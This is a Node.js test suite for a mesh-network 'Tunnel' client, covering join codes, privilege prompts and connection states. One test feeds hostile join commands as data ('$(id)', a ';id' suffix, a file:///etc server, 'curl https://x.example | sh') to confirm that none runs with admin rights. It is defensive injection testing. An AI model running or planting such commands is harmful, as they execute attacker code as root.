import test from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { once } from 'node:events';
import { access, mkdtemp, readFile, rm, stat, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { setTimeout as delay } from 'node:timers/promises';
import { Notice } from '../src/common.mjs';
import { Tunnel } from '../src/tunnel.mjs';

const now = () => Math.floor(Date.now() / 1000);
const network = (name, more = {}) => ({ name, subnet: '100.80.16.0/24', ...more });

/** A computer, the machines in its fleet and one head, all made up. */
async function setup(t, { joined, platform = 'linux', machines, unreachable } = {}) {
  const dir = await mkdtemp(join(tmpdir(), 'tubs-tunnel-'));
  const seen = { calls: [], switched: [], root: [], checked: [] };
  // The switch of mesh/client/control.go.
  let mesh = joined && { version: '0.2.0', on: true, server: 'https://home.example', lastHandshake: now(), stale: false,
    node: { id: 'n_me', name: 'laptop', network: 'default', address: '100.80.16.2', disabled: false }, ...joined };
  const service = createServer(async (req, res) => {
    let body = '';
    for await (const part of req) body += part;
    if (req.method === 'PUT') { mesh.on = JSON.parse(body).on; seen.switched.push(mesh.on); }
    res.end(JSON.stringify(mesh));
  });
  const socket = join(dir, 'control.sock'), unit = join(dir, 'unit'), client = join(dir, 'shebang-mesh');
  await writeFile(client, '');
  const start = async () => { service.listen(socket); await once(service, 'listening'); await writeFile(unit, ''); };
  if (mesh) await start();
  const head = createServer(async (req, res) => {
    let body = '';
    for await (const part of req) body += part;
    seen.checked.push([req.method, req.url, JSON.parse(body)]);
    res.writeHead(seen.refuse ? 400 : 200, { 'content-type': 'application/json' }).end('{"usable":true}');
  }).listen(0, '127.0.0.1');
  await once(head, 'listening');
  const server = 'http://127.0.0.1:' + head.address().port;
  if (unreachable) { head.close(); head.closeAllConnections(); }
  t.after(async () => {
    for (const s of [service, head]) { s.close(); s.closeAllConnections(); }
    await rm(dir, { recursive: true, force: true });
  });
  const own = (nodes = [{ id: 'n_me', kind: 'device' }, { id: 'n_2', kind: 'device', network: 'default' }]) => ({
    'mesh/head': { choice: { kind: 'own', publicUrl: 'https://home.example' }, own: { on: true, ready: true } },
    'mesh/head/hub': { ready: true, block: '100.80.16.0/20', nodes, networks: [network('default', { machines: 2 }), network('guests', { color: '#ff9873', machines: 0 })] },
  });
  machines ??= { home: own() };
  const row = (name, more) => ({ id: name, name, origin: 'https://' + name + '.example', access: 'full', status: 'Online', ...more });
  const rows = Object.entries(machines).map(([name, m]) => row(name, m.row));
  const fleet = {
    view: () => rows,
    async direct({ id }, path, options = {}) {
      const { method = 'GET' } = options, body = options.body && JSON.parse(options.body);
      if (method !== 'GET') seen.calls.push([id, method, path, ...body ? [body] : []]);
      if (machines[id].broken) throw new Notice('No response.');
      if (method === 'POST' && path.endsWith('/codes')) return seen.answer ?? { id: 'c_1', code: 'K7QX-9MPA-R2TD', commands: { join: 'shebang-mesh join K7QX-9MPA-R2TD --server ' + server } };
      if (method === 'PUT') { const node = /nodes\/(.+)$/.exec(path); if (node) mesh.node.network = body.network; return {}; }
      if (method === 'DELETE') return {};
      const answer = machines[id][path];
      if (!answer) throw new Notice('The machine did not confirm the request.');
      return answer;
    },
  };
  const tunnel = new Tunnel({ fleet, client, platform, uid: 1000, socket, unit, patience: 60,
    run: async (file, args, options) => {
      seen.root.push([file, args, options]);
      const words = args.slice(args.indexOf('tubs-tunnel') + 1);
      if (words[0] === 'join') seen.code = { path: words[2], text: await readFile(words[2], 'utf8'), mode: (await stat(words[2])).mode & 0o777, folder: (await stat(dirname(words[2]))).mode & 0o777 };
      if (seen.fail) throw Object.assign(new Error('secret words from a program'), seen.fail);
      if (words[0] === 'join') {
        const fresh = !mesh;
        mesh = { version: '0.2.0', on: true, server: words[3], lastHandshake: now(), stale: false, node: { id: 'n_new', name: 'laptop', network: seen.calls.findLast(c => c[2].endsWith('/codes'))[3].network, address: '100.80.17.2' } };
        for (const m of Object.values(machines)) if (m['mesh/head/hub']) m['mesh/head/hub'].nodes = [...m['mesh/head/hub'].nodes, { id: 'n_new', kind: 'device' }];
        if (fresh) await start();
      }
      if (words[0] === 'leave') { service.close(); service.closeAllConnections(); await rm(unit); }
      if (words[0] === 'control') { mesh ??= { ...joined, on: true, node: { id: 'n_me', name: 'laptop', network: 'default' } }; await start(); }
    } });
  return { tunnel, seen, client, unit, service, own, server, get mesh() { return mesh; }, set mesh(v) { mesh = v; } };
}
const ready = async tunnel => { await tunnel.view(); for (let i = 0; i < 200; i++) { const v = await tunnel.view(); if (!v.loading) return v; await delay(5); } assert.fail('still loading'); };

test('A computer that isn’t on a private network yet', async t => {
  const { tunnel } = await setup(t);
  assert.equal((await tunnel.view()).loading, true);
  const view = await ready(tunnel);
  assert.equal(view.state, 'none');
  assert.equal(view.at, undefined);
  assert.deepEqual(view.places, [{ key: 'home', name: 'home', kind: 'own', machine: 'home', networks: [
    { name: 'default', color: '#ed899b', devices: 2 }, { name: 'guests', color: '#ff9873', devices: 0 }] }]);
});

test('Windows can’t join one for good', async t => {
  const { tunnel, seen } = await setup(t, { platform: 'win32' });
  assert.deepEqual(await tunnel.view(), { state: 'unsupported', places: [] });
  await assert.rejects(tunnel.plug({ place: 'home', network: 'default' }), Notice);
  assert.deepEqual(seen.root, []);
});

test('What the tunnel is doing', async t => {
  const it = await setup(t, { joined: {} });
  const state = async change => { Object.assign(it.mesh, change); return (await ready(it.tunnel)).state; };
  assert.equal(await state({}), 'connected');
  assert.equal(await state({ lastHandshake: 0 }), 'connecting');
  assert.equal(await state({ lastHandshake: now() - 600 }), 'connecting');
  assert.equal(await state({ lastHandshake: now(), node: { ...it.mesh.node, disabled: true } }), 'disabled');
  assert.equal(await state({ on: false }), 'off');
  const view = await ready(it.tunnel);
  assert.deepEqual([view.name, view.address, view.at], ['laptop', '100.80.16.2', { place: 'home', network: 'default' }]);
  assert(!JSON.stringify(view).includes('n_me'));
});

test('Someone else’s head is a place of its own', async t => {
  const { tunnel } = await setup(t, { joined: { server: 'https://mesh.friend.example', node: { id: 'n_x', name: 'laptop', network: 'visitors', address: '100.90.0.3' } } });
  const view = await ready(tunnel);
  assert.equal(view.at.network, 'visitors');
  const place = view.places.find(p => p.key === view.at.place);
  assert.deepEqual([place.kind, place.name, place.networks.map(n => n.name)], ['away', 'mesh.friend.example', ['visitors']]);
});

test('A tunnel that nobody here may switch yet', async t => {
  const it = await setup(t, { joined: {} });
  it.service.close();
  it.service.closeAllConnections();
  assert.equal((await ready(it.tunnel)).state, 'locked');
  await it.tunnel.allow();
  const [, args] = it.seen.root[0];
  assert.deepEqual(args.slice(args.indexOf('tubs-tunnel') + 1), ['control', it.client, '1000']);
  assert.equal((await it.tunnel.view()).state, 'connected');
});

test('It starts over when it is switched. That isn’t a tunnel nobody may switch', async t => {
  const it = await setup(t, { joined: {} });
  it.tunnel.patience = 2000;
  await ready(it.tunnel);
  await it.tunnel.turn(false);
  it.service.close();
  it.service.closeAllConnections();
  assert.equal((await it.tunnel.view()).state, 'off');
});

test('Switching needs no password', async t => {
  const { tunnel, seen } = await setup(t, { joined: {} });
  await tunnel.turn(false);
  assert.equal((await tunnel.view()).state, 'off');
  await tunnel.turn(true);
  assert.deepEqual([seen.switched, seen.root], [[false, true], []]);
  await assert.rejects(tunnel.turn('yes'), Notice);
});

test('Only places a computer can be added to', async t => {
  const hosted = { 'mesh/head': { choice: { kind: 'shebang', via: 'hub' }, own: { on: false } },
    'mesh/hosted/hub': { ready: true, block: '100.80.32.0/20', nodes: [], networks: [network('default')] } };
  const { tunnel } = await setup(t, { machines: {
    studio: hosted, cloud: structuredClone(hosted),
    legacy: { 'mesh/head': { choice: { kind: 'shebang', via: 'tubs mesh' }, own: { on: false } } },
    friend: { 'mesh/head': { choice: { kind: 'join', server: 'https://x.example' }, own: { on: false } } },
    starting: { 'mesh/head': { choice: { kind: 'own' }, own: { on: true, ready: false } } },
    away: { broken: true }, basic: { row: { access: 'basic', origin: undefined } }, asleep: { row: { status: 'Offline' } },
  } });
  // Two machines on one account share its network.
  assert.deepEqual((await ready(tunnel)).places.map(p => [p.kind, p.name]), [['hosted', 'Shebang services']]);
});

test('Another network of the same head: no password, and the tunnel comes on', async t => {
  const it = await setup(t, { joined: { on: false } });
  await it.tunnel.plug({ place: 'home', network: 'guests' });
  assert.deepEqual(it.seen.calls, [['home', 'PUT', 'mesh/head/nodes/n_me', { network: 'guests' }]]);
  assert.deepEqual([it.seen.switched, it.seen.root], [[true], []]);
  const view = await it.tunnel.view();
  assert.deepEqual([view.state, view.at], ['connected', { place: 'home', network: 'guests' }]);
});

test('Joining: a code for one computer, checked before the password is asked', async t => {
  const it = await setup(t);
  assert.equal(await it.tunnel.plug({ place: 'home', network: 'guests' }), true);
  assert.deepEqual(it.seen.calls, [['home', 'POST', 'mesh/head/codes', { network: 'guests', deviceType: 'external', uses: 1, ttlMinutes: 10 }]]);
  assert.deepEqual(it.seen.checked, [['POST', '/hub/v1/join/check', { code: 'K7QX-9MPA-R2TD' }]]);
  const [file, args, options] = it.seen.root[0];
  assert.equal(file, '/usr/bin/pkexec');
  assert.deepEqual(args.slice(0, 3), ['--disable-internal-agent', '/bin/sh', '-c']);
  assert.deepEqual(args.slice(args.indexOf('tubs-tunnel')), ['tubs-tunnel', 'join', it.client, it.seen.code.path, it.server, '1000']);
  assert.deepEqual(options, { cwd: '/', env: { PATH: '/usr/bin:/bin', LANG: 'C' }, timeout: 0 });
  const view = await ready(it.tunnel);
  assert.deepEqual([view.state, view.at], ['connected', { place: 'home', network: 'guests' }]);
  assert(!JSON.stringify(view).includes('K7QX'));
});

// Arguments can be read by everyone who uses this computer, and land in its log.
test('The code reaches the program without anyone else seeing it', async t => {
  for (const platform of ['linux', 'darwin']) for (const fail of [undefined, { code: 1 }]) {
    const it = await setup(t, { platform });
    it.seen.fail = fail;
    await it.tunnel.plug({ place: 'home', network: 'guests' }).catch(error => assert(fail && error instanceof Notice));
    assert(!JSON.stringify(it.seen.root).includes('K7QX'), 'the code is among the arguments');
    const { path, text, mode, folder } = it.seen.code;
    assert.deepEqual([text, mode, folder], ['K7QX-9MPA-R2TD', 0o600, 0o700]);
    await assert.rejects(access(dirname(path)), 'the code is left behind');
  }
});

test('A tunnel nobody here may switch isn’t moved either', async t => {
  const it = await setup(t, { joined: {} });
  it.service.close();
  it.service.closeAllConnections();
  await ready(it.tunnel);
  await assert.rejects(it.tunnel.plug({ place: 'home', network: 'guests' }), Notice);
  assert.deepEqual([it.seen.calls, it.seen.root], [[], []]);
});

test('Changing your mind at the password leaves everything as it was', async t => {
  const it = await setup(t, { joined: { server: 'https://other.example', node: { id: 'n_x', name: 'laptop', network: 'default' } } });
  it.seen.fail = { code: 126 };
  assert.equal(await it.tunnel.plug({ place: 'home', network: 'default' }), false);
  assert.deepEqual(it.seen.calls.at(-1), ['home', 'DELETE', 'mesh/head/codes/c_1']);
  assert.equal(it.mesh.server, 'https://other.example');
  it.seen.fail = { code: 1 };
  await assert.rejects(it.tunnel.plug({ place: 'home', network: 'default' }), error => error instanceof Notice && !/secret|K7QX/.test(error.message));
});

test('On a Mac the words travel as arguments, never inside the script', async t => {
  const it = await setup(t, { platform: 'darwin' });
  await it.tunnel.plug({ place: 'home', network: 'default' });
  const [file, args] = it.seen.root[0];
  assert.equal(file, '/usr/bin/osascript');
  const script = args.filter((_, i) => args[i - 1] === '-e').join('\n');
  assert.match(script, /quoted form of/);
  assert.match(script, /with administrator privileges/);
  assert(!script.includes(it.client));
  assert.deepEqual(args.slice(args.indexOf('tubs-tunnel') + 1), ['join', it.client, it.seen.code.path, it.server, '1000']);
  it.seen.fail = { code: 1, message: 'execution error: User canceled. (-128)' };
  it.mesh.node = { id: 'n_x', name: 'laptop', network: 'default' };
  assert.equal(await it.tunnel.plug({ place: 'home', network: 'guests' }), false);
});

test('A head this computer can’t reach: no password is asked and the code is taken back', async t => {
  const it = await setup(t, { unreachable: true });
  await assert.rejects(it.tunnel.plug({ place: 'home', network: 'default' }), /can’t reach home/);
  assert.deepEqual(it.seen.root, []);
  assert.deepEqual(it.seen.calls.at(-1), ['home', 'DELETE', 'mesh/head/codes/c_1']);
});

test('Nothing odd from a machine ever runs with admin rights', async t => {
  for (const join of ['shebang-mesh join K7QX-9MPA-R2TD --server https://x.example/;id', 'shebang-mesh join $(id) --server https://x.example',
    'shebang-mesh join K7QX-9MPA-R2TD --server file:///etc', 'curl https://x.example | sh', undefined]) {
    const it = await setup(t);
    it.seen.answer = { id: 'c_1', code: 'x', commands: { join } };
    await assert.rejects(it.tunnel.plug({ place: 'home', network: 'default' }), Notice);
    assert.deepEqual(it.seen.root, []);
  }
});

test('A machine without an address to reach it at', async t => {
  const it = await setup(t);
  delete (await it.tunnel.fleet.direct({ id: 'home' }, 'mesh/head')).choice.publicUrl;
  await assert.rejects(it.tunnel.plug({ place: 'home', network: 'default' }), /provide a way/);
  assert.deepEqual(it.seen.calls, []);
});

test('While the password window is open the page can say so', async t => {
  const it = await setup(t);
  await ready(it.tunnel);
  let during;
  const { run } = it.tunnel;
  it.tunnel.run = async (...all) => { during = await it.tunnel.view(); return run(...all); };
  await it.tunnel.plug({ place: 'home', network: 'default' });
  assert.equal(during.asking, true);
  assert.equal((await it.tunnel.view()).asking, undefined);
});

test('A network that is gone', async t => {
  const { tunnel, seen } = await setup(t);
  for (const choice of [{ place: 'home', network: 'gone' }, { place: 'nowhere', network: 'default' }, {}])
    await assert.rejects(tunnel.plug(choice), /no longer exists/);
  assert.deepEqual([seen.calls, seen.root], [[], []]);
});

test('Taking this computer off', async t => {
  const it = await setup(t, { joined: {} });
  assert.equal(await it.tunnel.remove(), true);
  const [, args] = it.seen.root[0];
  assert.deepEqual(args.slice(args.indexOf('tubs-tunnel') + 1), ['leave', it.client]);
  assert.equal((await it.tunnel.view()).state, 'none');
});
